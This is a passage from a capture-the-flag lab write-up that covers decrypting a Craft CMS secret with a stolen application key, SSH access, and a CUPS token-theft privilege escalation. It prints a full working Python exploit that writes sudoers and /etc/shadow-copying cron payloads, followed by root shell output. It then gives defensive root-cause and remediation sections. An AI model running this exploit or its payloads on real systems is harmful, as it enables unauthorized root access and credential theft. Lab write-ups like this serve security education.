    [value] => u0E7OgbBeWhhPn1HajsFMDg0ZDJhNzUwZTUyNGMxYjBlZDk0MGFkZWE5MmEyMzc0ZjhmMmM4OGNiNTRiNDAzZTA2YWFjM2U5OWU2YWIzMGUPrGNmIwqUOPL3Y0gahxRF5wvwsBHdA3Pf4+d1XnQ4I3W/cqDF7Pr/58qVfPoNl5w=
    [dateCreated] => 2026-07-16 03:19:52
    [dateUpdated] => 2026-07-16 03:19:52
)
```
- The displayed database row confirms an encrypted `mailRelayPassword` setting. The excerpt does not show a `mailRelayUser` row; the association with `aporter` is supported by the later successful SSH login, not by the row shown here.

```text
Result for Decryption : <redacted>
```
- Rather than independently guessing the cipher mode, IV handling, and padding, the command calls Craft’s native `$app->getSecurity()->decryptByKey()` method. This uses the application’s own cryptographic implementation. The successful SSH login shown below is the practical validation that the recovered value was accepted for the `aporter` account.
- **Key-management lesson:** encryption at rest does not protect a secret from an attacker who can read both the ciphertext and the application key. In this lab, RCE exposed the `.env` file, and the same application environment could then decrypt the database value. This does not mean encryption is useless; it means key access must be separated and tightly controlled.


```text
aporter@portal:~$ id
uid=1001(aporter) gid=1001(aporter) groups=1001(aporter)
aporter@portal:~$ whoami
aporter
aporter@portal:~$ ls -la
total 28
drwxr-x--- 3 aporter aporter 4096 Sep 23 13:14 .
drwxr-xr-x 3 root    root    4096 Sep 23 13:14 ..
drwx------ 2 aporter aporter 4096 Sep 23 13:14 .cache
-rw-r--r-- 1 aporter aporter  807 Mar 31  2024 .profile
-rw-r----- 1 aporter aporter   33 Nov 28 10:35 user.txt
aporter@portal:~$ cat user.txt
<redacted>
```
- We got an SSH shell as aporter and grabbed the user flag!!!

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:**
Reading `.env` exposed the Craft application key and database credentials. The PHP command then queried the `htbairways_settings` table and displayed an encrypted `mailRelayPassword` value. Craft’s native decryption method recovered the value, and the subsequent SSH session confirms that the recovered password was accepted for `aporter` on `10.13.37.10`.

#### Step 8 — Local Enumeration & Privilege Escalation
**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Find a privesc factor after getting user access, to get root access

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**
```bash
aporter@portal:~$ ps aux | grep root
aporter@portal:~$ ss -tlnp
aporter@portal:~$ dpkg -l | grep cups
```
- The point is to look for processes connected to root, check what ports and services are running, and fingerprint the version of the service we found.

```python
#!/usr/bin/env python3
import gzip
import socket
import struct
import subprocess
import sys
import threading
import time

# Target and attacker configuration
ATTACKER = "aporter"
CAPTURE_HOST, CAPTURE_PORT = "127.0.0.1", 9189
IPP_HOST, IPP_PORT = "127.0.0.1", 631

# IPP (Internet Printing Protocol) Tags & Operations constants
T_OP, T_PRINTER, T_END = 0x01, 0x04, 0x03
T_INT, T_BOOL, T_NAME, T_KEYWORD = 0x21, 0x22, 0x42, 0x44
T_URI, T_CHARSET, T_LANG, T_MIME = 0x45, 0x47, 0x48, 0x49
OP_PRINT_JOB, OP_RESUME_PRINTER = 0x0002, 0x0011
OP_ADD_MODIFY_PRINTER, OP_ACCEPT_JOBS, OP_CREATE_LOCAL_PRINTER = 0x4003, 0x4008, 0x4028

# --- Helper functions for crafting IPP packets ---
def a(tag, name, val):
    n, v = name.encode(), val.encode()
    return bytes([tag]) + struct.pack(">H", len(n)) + n + struct.pack(">H", len(v)) + v

def ab(name, val):
    return a_raw(T_BOOL, name, b"\x01" if val else b"\x00")

def a_raw(tag, name, v):
    n = name.encode()
    return bytes([tag]) + struct.pack(">H", len(n)) + n + struct.pack(">H", len(v)) + v

def req(op, rid, oa, pa=None, doc=b""):
    p = bytearray(struct.pack(">BBHI", 2, 0, op, rid))
    p.append(T_OP)
    for x in oa:
        p.extend(x)
    if pa:
        p.append(T_PRINTER)
        for x in pa:
            p.extend(x)
    p.append(T_END)
    p.extend(doc)
    return bytes(p)

def post(res, body, auth=None, timeout=4.0):
    h = [f"POST {res} HTTP/1.1", f"Host: {IPP_HOST}:{IPP_PORT}", "Content-Type: application/ipp",
         f"Content-Length: {len(body)}", "Connection: close"]
    if auth:
        h.append(f"Authorization: Local {auth}")
    r = ("\r\n".join(h) + "\r\n\r\n").encode("latin1") + body
    with socket.create_connection((IPP_HOST, IPP_PORT), timeout=timeout) as s:
        s.settimeout(timeout)
        s.sendall(r)
        buf = bytearray()
        while b"\r\n\r\n" not in buf:
            c = s.recv(65536)
            if not c:
                break
            buf.extend(c)
        hh, _, rest = bytes(buf).partition(b"\r\n\r\n")
        cl = 0
        for ln in hh.split(b"\r\n"):
            if ln.lower().startswith(b"content-length:"):
                cl = int(ln.split(b":", 1)[1].strip())
        pl = bytearray(rest)
        while len(pl) < cl:
            c = s.recv(65536)
            if not c:
                break
            pl.extend(c)
        sl = hh.split(b"\r\n", 1)[0].split()
        return (int(sl[1]) if len(sl) > 1 else 0), bytes(pl[:cl] if cl else pl)

def st(p):
    return struct.unpack(">H", p[2:4])[0] if len(p) >= 4 else -1

def common():
    return [a(T_CHARSET, "attributes-charset", "utf-8"),
            a(T_LANG, "attributes-natural-language", "en"),
            a(T_NAME, "requesting-user-name", ATTACKER)]

def admin(tok, op, rid, name, pa=None):
    c, p = post("/admin/", req(op, rid, common() + [a(T_URI, "printer-uri",
               f"ipp://localhost:631/printers/{name}")], pa), auth=tok)
    return c, st(p)

def print_job(name, rid, payload):
    c, p = post(f"/printers/{name}", req(OP_PRINT_JOB, rid,
               common() + [a(T_URI, "printer-uri", f"ipp://localhost:631/printers/{name}"),
                           a(T_MIME, "document-format", "application/vnd.cups-raw"),
                           a(T_KEYWORD, "compression", "gzip"),
                           a(T_NAME, "job-name", "pwn")], doc=gzip.compress(payload)))
    return c, st(p)

# --- Fake server to steal the CUPS token ---
class Cap(threading.Thread):
    def __init__(self, port):
        super().__init__(daemon=True)
        self.port, self.token = port, None

    def run(self):
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            s.bind((CAPTURE_HOST, self.port))
            s.listen(5)
            s.settimeout(0.2)
            end = time.time() + 25
            while time.time() < end and not self.token:
                try:
                    c, _ = s.accept()
                except socket.timeout:
                    continue
                with c:
                    d = b""
                    c.settimeout(5)
                    while b"\r\n\r\n" not in d:
                        x = c.recv(4096)
                        if not x:
                            break
                        d += x
                    tok = None
                    for ln in d.decode("latin1", "replace").splitlines():
                        if ln.lower().startswith("authorization: local "):
                            tok = ln.split(None, 2)[2]
                    if tok:
                        self.token = tok
                        # Reply with 200 OK once we've got the token
                        ipp = (b"\x02\x00\x00\x00\x00\x00\x00\x01\x01"
                               b"\x47\x00\x12attributes-charset\x00\x05utf-8"
                               b"\x48\x00\x1battributes-natural-language\x00\x02en\x03")
                        c.sendall(b"HTTP/1.1 200 OK\r\nContent-Type: application/ipp\r\nContent-Length: "
                                   + str(len(ipp)).encode() + b"\r\nConnection: close\r\n\r\n" + ipp)
                    else:
                        # Bait CUPS into sending the token with an HTTP 401
                        c.sendall(b"HTTP/1.1 401 Unauthorized\r\nWWW-Authenticate: Local trc=\"y\"\r\n"
                                  b"Content-Length: 0\r\nConnection: close\r\n\r\n")

# --- Arbitrary File Write function ---
def drop(tok, tag, path, payload, tries=12):
    for i in range(tries):
        name = f"{tag}{i}{time.time_ns() % 100000}"
        c, s = admin(tok, OP_ADD_MODIFY_PRINTER, 100 + i, name, [
            a(T_URI, "device-uri", f"file://{path}"),
            a(T_NAME, "printer-name", name),
            a(T_NAME, "ppd-name", "raw"),
            ab("printer-is-temporary", False),
            ab("printer-is-accepting-jobs", True),
            a_raw(T_INT, "printer-state", struct.pack(">i", 3)),
        ])
        admin(tok, OP_ACCEPT_JOBS, 300 + i, name)
        admin(tok, OP_RESUME_PRINTER, 400 + i, name)
        pc, ps = print_job(name, 500 + i, payload)
        print(f"    [{tag}] queue add 0x{s:04x} / print HTTP {pc} 0x{ps:04x}", flush=True)
        time.sleep(1.0)

def is_root():
    r = subprocess.run(["sudo", "-n", "/bin/sh", "-c", "id"], capture_output=True, text=True)
    return r.returncode == 0, (r.stdout + r.stderr).strip()

# --- Main Execution ---
def main():
    # 1. Run the listener to steal the token
    cap = Cap(CAPTURE_PORT)
    cap.start()
    time.sleep(0.4)
    
    # 2. Trigger CUPS to contact our fake listener
    body = req(OP_CREATE_LOCAL_PRINTER, 3,
               common() + [a(T_URI, "printer-uri", "ipp://localhost:631/")],
               [a(T_NAME, "printer-name", "tokenleak"),
                a(T_URI, "device-uri", f"ipp://{CAPTURE_HOST}:{CAPTURE_PORT}/ipp/print")])
    raw = (f"POST / HTTP/1.1\r\nHost: {IPP_HOST}:{IPP_PORT}\r\nContent-Type: application/ipp\r\n"
           f"Content-Length: {len(body)}\r\nConnection: close\r\n\r\n").encode("latin1") + body
    s = socket.create_connection((IPP_HOST, IPP_PORT), timeout=4)
    s.sendall(raw)
    s.settimeout(2)
    try:
        s.recv(4096)
    except Exception:
        pass
    s.close()
    
    cap.join(timeout=20)
    if not cap.token:
        print("[-] no token"); return 1
    tok = cap.token
    print("[+] Local token:", tok, flush=True)

    # 3. Use the token to write into /etc/sudoers.d/
    print("[*] step 1: write sudoers fragment", flush=True)
    drop(tok, "sw", "/etc/sudoers.d/aporter-pwn",
         f"{ATTACKER} ALL=(ALL) NOPASSWD: ALL\n".encode())
    ok, out = is_root()
    print(f"[*] sudo -n id -> rc_ok={ok} :: {out}", flush=True)
    if ok:
        print("[+] ROOT via sudoers", flush=True)
        return 0

    # 4. Fallback: if sudoers fails, write to a cronjob
    print("[*] step 2: fallback /etc/cron.d", flush=True)
    drop(tok, "cw", "/etc/cron.d/aporter-pwn",
         f"* * * * * root cp /etc/shadow /tmp/shadow-{ATTACKER} 2>/dev/null; chmod 644 /tmp/shadow-{ATTACKER}\n".encode())
    print("[*] waiting up to 90s for cron...", flush=True)
    for _ in range(90):
        ok, out = is_root()
        if ok:
            print("[+] ROOT via cron", flush=True)
            return 0
        if subprocess.run(["test", "-f", f"/tmp/shadow-{ATTACKER}"]).returncode == 0:
            print("[+] cron payload executed (root-owned /tmp/shadow-%s)" % ATTACKER, flush=True)
            return 0
        time.sleep(1)
    print("[-] no root yet", flush=True)
    return 1

if __name__ == "__main__":
    sys.exit(main())
```
- What's actually happening in this exploit, in simple terms:
A simplified analogy: "The Privileged Print-Service Manager"
Think of the root-running CUPS daemon as a privileged print-service manager. The advisory describes a specific authentication-coercion and printer-configuration sequence, not a general property that CUPS is "naive".

Rule 1: In the lab scenario, the local user `aporter` is able to submit a printer-creation request to the local CUPS service.
  
Rule 2: The advisory describes an authentication-coercion behavior in which CUPS can send a reusable local authorization token to an attacker-controlled local IPP service.

Rule 3: The advisory describes using the captured token with the affected printer-management path to obtain an arbitrary root file overwrite under the specified conditions.

This `exploit.py` script automates the token-capture and file-write sequence described above. It is a protocol-level behavior, not social engineering.

**Important CVE-validation caveat:** The CVE-2026-34990 advisory states that the file-URI queue is combined with `printer-is-shared=true`. The displayed `drop()` function sets `printer-is-temporary`, `printer-is-accepting-jobs`, and `printer-state`, but does not set `printer-is-shared=true`. In addition, the package output shows `libcups2t64` but not the installed `cups-daemon` package version. Ubuntu’s advisory lists `2.4.7-1.2ubuntu7.13` as fixed for Ubuntu 24.04; the displayed `libcups2t64` build is `2.4.7-1.2ubuntu7.14`. The OS release and daemon package build are not shown, so this evidence does not establish that the daemon was vulnerable to CVE-2026-34990. The lab’s successful root result is recorded, but the exact vulnerability attribution and the relationship between the shown script and the working run need confirmation from the original lab files/logs.

> What the script runs covers 3 acts of the CUPS exploit:

- ACT 1: Setting the Trap
    Function in the script: class Cap(threading.Thread)
    What happens? The script opens a "fake shop" (server listener) at local address 127.0.0.1 port 9189. This shop pretends to be a printer.
    The fake listener waits for CUPS to connect. If the expected `Authorization: Local` header is received, the script stores the token. Otherwise, it responds with an HTTP 401 challenge using `WWW-Authenticate: Local trc="y"`.

-  ACT 2: Stealing the Vault Key (The Token Leak)
    Function in the script: the beginning of def main()
    What happens? The script tells CUPS: "Hey CUPS, please add a new printer, its address is at my fake shop (port 9189) okay?".
    The script submits a local-printer request whose device URI points to the listener. The intended result is that CUPS connects to the listener and sends an `Authorization: Local` token, which the listener stores. The recorded run later prints a redacted local token. The packet exchange itself is not included in the evidence.
    Current status: we (user aporter) now hold CUPS's VIP Access Card (Admin Token).

-  ACT 3: Writing the Magic Letter (Arbitrary File Write)
    Function in the script: def drop(tok, tag, path, payload, tries=12)
    What happens? Now that we have the Admin Token, we can tell CUPS (running as ROOT) to do pretty much anything.
    The script then attempts to configure a printer with a `file://` device URI and submit a print job whose content is a sudoers fragment. The run output reports successful queue/print responses and `sudo -n id` returns `uid=0(root)`.
    Payload (the "print job"): we send a "print job." But instead of printing ink onto paper, we tell CUPS to "print" (write) this magic text into that file:
    aporter ALL=(ALL) NOPASSWD: ALL
    The script’s final check reports `uid=0(root)`, and the subsequent shell output confirms `whoami` returns `root`. The transcript does not separately display the contents or metadata of `/etc/sudoers.d/aporter-pwn`; the successful `sudo -n id` check is the recorded validation.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**
```text
root           1  0.0  0.3  21968 13132 ?        Ss   10:34   0:03 /sbin/init
root          53  0.0  0.4  50356 17072 ?        Ss   10:34   0:01 /usr/lib/systemd/systemd-journald
root         112  0.0  0.1  24396  6552 ?        Ss   10:34   0:00 /usr/lib/systemd/systemd-udevd
root         280  0.0  0.0   7224  2688 ?        Ss   10:35   0:00 /usr/sbin/cron -f -P
root         281  0.0  0.1  19152  6692 ?        Ss   10:35   0:00 /usr/sbin/cupsd -f
root         289  0.0  0.9 242756 37960 ?        Ss   10:35   0:02 php-fpm: master process (/etc/php/8.3/fpm/php-fpm.conf)
root         314  0.0  0.2  18020  8636 ?        Ss   10:35   0:00 /usr/lib/systemd/systemd-logind
root         340  0.0  0.3 468600 13248 ?        Ssl  10:35   0:00 /usr/libexec/udisks2/udisksd
root         348  0.0  0.2  12024  8212 ?        Ss   10:35   0:00 sshd: /usr/sbin/sshd -D [listener] 0 of 10-100 startups
root         355  0.0  0.0  11160  2108 ?        Ss   10:35   0:00 nginx: master process /usr/sbin/nginx -g daemon on; master_process on;
root         374  0.0  0.0   6148  2112 pts/0    Ss+  10:35   0:00 /sbin/agetty -o -p -- \u --noclear --keep-baud - 115200,38400,9600 linux
root        1439  0.0  0.2  14968 10668 ?        Ss   14:01   0:00 sshd: aporter [priv]
aporter     1677  0.0  0.0   7076  2116 pts/2    S+   14:20   0:00 grep --color=auto root

State    Recv-Q   Send-Q     Local Address:Port     Peer Address:Port  Process  
LISTEN   0        4096             0.0.0.0:22            0.0.0.0:*              
LISTEN   0        511              0.0.0.0:80            0.0.0.0:*              
LISTEN   0        4096           127.0.0.1:631           0.0.0.0:*              
LISTEN   0        80             127.0.0.1:3306          0.0.0.0:*              
LISTEN   0        4096       127.0.0.53%lo:53            0.0.0.0:*              
LISTEN   0        4096          127.0.0.54:53            0.0.0.0:*              
LISTEN   0        4096                [::]:22               [::]:*              
LISTEN   0        511                 [::]:80               [::]:*              
LISTEN   0        4096               [::1]:631              [::]:*

ii  libcups2t64:amd64                 2.4.7-1.2ubuntu7.14                              amd64        Common UNIX Printing System(tm) - Core library
```
- The process listing shows `cupsd` running as root, and the package listing shows `libcups2t64` version `2.4.7-1.2ubuntu7.14`. The excerpt does not show the installed `cups` or `cups-daemon` package version. Upstream CUPS version numbers alone are not enough to establish vulnerability on Ubuntu because Ubuntu may backport security fixes.

Run exploit.py and get access as Root, then grab the root flag
```bash
aporter@portal:/tmp$ wc -l exploit.py
219 exploit.py
aporter@portal:/tmp$ python3 exploit.py
[+] Local token: <redacted>
[*] step 1: write sudoers fragment
    [sw] queue add 0x0000 / print HTTP 200 0x0000
    [sw] queue add 0x0000 / print HTTP 200 0x0000
    [sw] queue add 0x0000 / print HTTP 200 0x0000
    [sw] queue add 0x0000 / print HTTP 200 0x0000
    [sw] queue add 0x0000 / print HTTP 200 0x0000
    [sw] queue add 0x0000 / print HTTP 200 0x0000
    [sw] queue add 0x0000 / print HTTP 200 0x0000
    [sw] queue add 0x0000 / print HTTP 200 0x0000
    [sw] queue add 0x0000 / print HTTP 200 0x0000
    [sw] queue add 0x0000 / print HTTP 200 0x0000
    [sw] queue add 0x0000 / print HTTP 200 0x0000
    [sw] queue add 0x0000 / print HTTP 200 0x0000
[*] sudo -n id -> rc_ok=True :: uid=0(root) gid=0(root) groups=0(root)
[+] ROOT via sudoers
aporter@portal:/tmp$ sudo -n /bin/bash -p
root@portal:/tmp# whoami
root
root@portal:/tmp# cat /root/root.txt
<redacted>
```
- PWNED!!!

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:**
The recorded output confirms that `cupsd` runs as root and that the script obtained a token, received successful queue/print responses, and passed the `sudo -n id` root check. This demonstrates a successful CUPS-related privilege-escalation path in the lab. However, the evidence currently provided is not sufficient to conclusively identify that path as CVE-2026-34990: the displayed script omits the advisory’s `printer-is-shared=true` attribute, and the installed daemon package version is not shown.

### Exploit / Solver Script (full chain summary)

```text
Short chain from start to finish (see the full script per step above):
1. RDP contractor:Contractor2026! -> sudo su -> enable wlan2/wlan3
2. Sniff wlan3 (monitor mode) -> capture jenny:<redacted>
3. Login /admin Craft CMS -> rce.py (Yii Gadget Chain) -> reverse shell www-data
4. cat .env -> grab CRAFT_SECURITY_KEY -> decryptByKey() -> <redacted>
5. ssh aporter@target -> user.txt
6. exploit.py (CUPS-related IPP token/file-write path; CVE mapping unconfirmed) -> `sudo -n id` returns `uid=0(root)` -> root shell -> root.txt
```

## 5. Failed Attempts & Lessons Learned

| Attempt | Why it failed | Lesson |
|---|---|---|
| Logging in with `admin:admin` on the `/miles` panel | Login succeeded but gave no escalation path whatsoever — pure dead end | Common credentials are still worth a quick try early on, but don't force it if it doesn't open a new path |
| Cracking the bcrypt hash for `admin` extracted via Blind SQLi | High bcrypt cost factor, wasted a lot of time with no result — rabbit hole | Once you find a faster RCE path (Yii Gadget Chain), there's no need to force the slower cracking route; validate a value is realistic before going all-in |
| Manually decrypting `mailRelayPassword` in Python (guessing cipher mode/IV/padding) | The attempt was not pursued; guessing the cryptographic parameters would have added uncertainty | Prefer the application’s native decryption API when it is available and authorized, then validate the result against the observed authentication outcome |

## 6. Root Cause

The evidence in this lab supports several contributing weaknesses. They should be treated as separate findings because each one has a different root cause and remediation.

1. **Wireless confidentiality and transport protection:** The SSID scan showed no `Privacy` capability, and the packet capture recorded a plaintext HTTP POST to `/miles/login.php` containing the `jenny` username and a redacted password. The demonstrated issue is the exposure of this specific credential submission over an open wireless network and HTTP. The capture does not prove that every network flow was unencrypted.
2. **Craft CMS Boolean-based SQL injection:** The target UI identified Craft CMS `5.9.8`. The Boolean checks in the script returned different results for `1=1` and `1=2`, and the notes record database-version, database-name, table, username, and password-hash extraction. This behavior is consistent with CVE-2026-31858, which affects Craft CMS versions through `5.9.8` and is fixed in `5.9.9`. The HTTP 500 response shown later is not evidence for this SQLi finding.
3. **Craft CMS authenticated Yii behavior-configuration RCE:** The RCE script submits a `fieldLayouts` configuration containing `AttributeTypecastBehavior` and event-related settings. The separate listener output records a connection from `10.13.37.10` and identifies the resulting process as `www-data`. The closest matching vendor advisory for this payload path is GHSA-qrgm-p9w5-rrfw / CVE-2026-44011, affecting Craft CMS 5.x versions below `5.9.18`. CVE-2026-25498 / GHSA-7jx7-3846-m7w7 is a different advisory and should not be conflated with this path.
4. **Application secret exposure:** The `www-data` shell could read `/var/www/portal/.env`, including `CRAFT_SECURITY_KEY`. A separate query returned an encrypted `mailRelayPassword` value, and Craft’s native `decryptByKey()` method was used to recover it. The subsequent SSH login as `aporter` confirms that the recovered value was accepted for that account. The security issue is that application-level filesystem access exposed both the encrypted value and the key needed by the application to decrypt it.
5. **CUPS-related local privilege escalation:** The process output shows `cupsd` running as root, and the recorded exploit run reports a local token, successful queue/print responses, and `uid=0(root)` from `sudo -n id`. This establishes the observed outcome in the lab. However, CVE-2026-34990 attribution remains **unconfirmed**: the advisory requires `printer-is-shared=true` for the described file-URI queue path, but that attribute is absent from the displayed `drop()` function. The package evidence lists `libcups2t64` version `2.4.7-1.2ubuntu7.14`, not the `cups-daemon` package version. Ubuntu’s advisory lists `2.4.7-1.2ubuntu7.13` as fixed for Ubuntu 24.04, so the upstream `2.4.7` version string alone cannot establish vulnerability when distribution backports are involved.

**Host and network context:** The writeup records `10.129.247.82` as the initial HTB target, `10.159.143.45/24` on the workstation’s `eth0`, `10.13.37.132` as the source of the captured HTTP POST, `10.13.37.10` as the portal/SSH host and reverse-shell peer, and `10.13.37.182:4444` as the callback address configured in the RCE script. These observations should not be presented as a fully mapped topology because the available evidence does not include the complete routing table or a packet-level path between all segments.

## 7. How to Prevent It (Defense Perspective)

### Remediation Recommendations

| Priority | Fix | Type | Effort |
|---|---|---|---|
| [CRITICAL] Immediate | Enable WPA2/WPA3 on all operational SSIDs, including "HTB International WiFi"; enforce end-to-end HTTPS for login forms (`/miles/login.php`) | Fix | Low |
| [CRITICAL] Immediate | Upgrade Craft CMS to a currently supported patched release. At minimum, the cited advisories list `5.9.9` for CVE-2026-31858 and `5.9.18` for CVE-2026-44011; verify the application branch and current vendor guidance before deployment. | Fix | Low |
| [HIGH] Short-term | Verify the installed `cups` and `cups-daemon` package versions against the OS vendor advisory, then install the vendor-fixed package if needed. Do not infer vulnerability from upstream `2.4.7` alone; Ubuntu 24.04 lists `2.4.7-1.2ubuntu7.13` as fixed for CVE-2026-34990. | Fix | Low |
| [HIGH] Short-term | Don't store `CRAFT_SECURITY_KEY` on the same server as the encrypted data — move it to a separate secret manager (Vault/KMS) | Hardening | Medium |
| [HIGH] Short-term | Restrict CUPS administration to trusted local administrators, disable unused printer-sharing and discovery features, and review IPP authentication and printer-device policies. | Hardening | Medium |
| [MEDIUM] Long-term | Implement network segmentation: the contractor workstation shouldn't have a direct path to any additional operational network without approval & monitoring | Architecture | High |
| [MEDIUM] Long-term | Monitor and validate unexpected object-configuration fields in Craft CMS requests as a detection aid; do not rely on a WAF signature alone as the primary fix. | Detection | Medium |

**Secure code example (secret storage mitigation):**
```bash
# Before (vulnerable) — the encryption key & encrypted data live on the same server
CRAFT_SECURITY_KEY=<redacted>   # in .env, readable if RCE is achieved

# After (safer) — the key is pulled from an external secret manager at runtime
CRAFT_SECURITY_KEY=$(vault kv get -field=craft_security_key secret/craft-cms)
```

## 8. Key Takeaways

- ✅ Open Wi-Fi + plaintext HTTP = a deadly combo for credential sniffing, even if you only grab 1 packet
- ✅ Don't give up too fast on one path (Blind SQLi) if it turns out to be a rabbit hole — always check for other nearby flaws (Yii Gadget Chain RCE)
- ✅ If the target app has a native decrypt function, use it instead of reverse-engineering the cryptography yourself
- ✅ `.env` is a treasure chest — always check it as soon as you land RCE, especially for a `SECURITY_KEY`
- ✅ The lab records a successful CUPS-related root path, but the exact CVE-2026-34990 attribution needs additional validation against the advisory and the complete working script.
- ✅ Recorded chain: Open Wi-Fi HTTP Credential Exposure → Craft CMS SQLi/RCE → Application Secret Decryption → SSH as `aporter` → CUPS-related Root Outcome

## 9. Short Timeline

| Time (relative) | Activity |
|---|---|
| 00:00 | Started nmap scan, found ports 22 & 3389 |
| 00:05 | Logged into RDP with `contractor`, checked `ip a`, found wlan2/wlan3 down |
| 00:10 | Enabled wlan2, scanned, found SSID "HTB International WiFi" (open) |
| 00:15 | Tried logging into `/miles` with `admin:admin` — dead end |
| 00:20 | Monitor mode on wlan3, sniffed for 120 seconds, got `jenny:<redacted>` |
| 00:30 | Logged into Craft CMS `/admin`, fingerprinted version 5.9.8, tried Blind SQLi (CVE-2026-31858) |
| 00:50 | Blind SQLi succeeded in extracting the admin hash, but cracking it became a rabbit hole |
| 01:00 | Ran the Yii behavior-configuration test; the separate listener output records a `www-data` shell |
| 01:10 | Read `.env`, decrypted `mailRelayPassword` → `<redacted>` |
| 03:51 (≈14:01) | SSH'd in as `aporter`, grabbed `user.txt` |
| 04:10 (≈14:20) | Local enumeration showed `cupsd` running as root and `libcups2t64` package version `2.4.7-1.2ubuntu7.14`; vulnerability status not established from this output alone |
| 04:20 | Ran the recorded CUPS-related script; `sudo -n id` returned `uid=0(root)`, then a root shell read `root.txt` 🏁 |

## References

1. Craft CMS Security Advisory, **ElementSearchController Blind SQL Injection (CVE-2026-31858 / GHSA-g7j6-fmwx-7vp8)**. Affected: `>= 5.0.0-RC1` through `5.9.8`; patched in `5.9.9`. https://github.com/craftcms/cms/security/advisories/GHSA-g7j6-fmwx-7vp8 — accessed 2026-11-30.
2. Craft CMS Security Advisory, **Potential authenticated Remote Code Execution via malicious attached Behavior (CVE-2026-44011 / GHSA-qrgm-p9w5-rrfw)**. Affected Craft CMS 5.x versions `< 5.9.18`; patched in `5.9.18`. https://github.com/craftcms/cms/security/advisories/GHSA-qrgm-p9w5-rrfw — accessed 2026-11-30.
3. Craft CMS Security Advisory, **Potential authenticated Remote Code Execution via malicious attached Behavior (CVE-2026-25498 / GHSA-7jx7-3846-m7w7)**. This is a separate advisory affecting Craft CMS 5.x versions `< 5.8.22`; included here to make the identifier distinction explicit. https://github.com/craftcms/cms/security/advisories/GHSA-7jx7-3846-m7w7 — accessed 2026-11-30.
4. Red Hat Bugzilla, **CVE-2026-34990: CUPS privilege escalation via arbitrary file overwrite due to coerced authentication**. The description specifies the `printer-is-shared=true` condition for the file-URI queue path. https://bugzilla.redhat.com/show_bug.cgi?id=CVE-2026-34990 — accessed 2026-11-30.
5. Ubuntu Security, **CVE-2026-34990**. Ubuntu 24.04 lists `cups` fixed in `2.4.7-1.2ubuntu7.13`; verify the exact OS release and installed daemon package before assigning vulnerability status. https://ubuntu.com/security/CVE-2026-34990 — accessed 2026-11-30.
6. OWASP, **OWASP Top 10**. Use the relevant categories as a general security reference; the specific findings in this writeup should be mapped to their vendor advisories and observed evidence. https://owasp.org/Top10/ — accessed 2026-11-30.
7. Related weakness classifications: CWE-89 (SQL Injection), CWE-470 (Use of Externally-Controlled Input to Select Classes or Code / Unsafe Reflection), and CWE-319 (Cleartext Transmission of Sensitive Information). Use CWE-479 only if the final CVE/advisory mapping and root-cause analysis support it.
8. A big shout-out to the HTB Community for being so helpful when we were backed into a corner and at a loss.
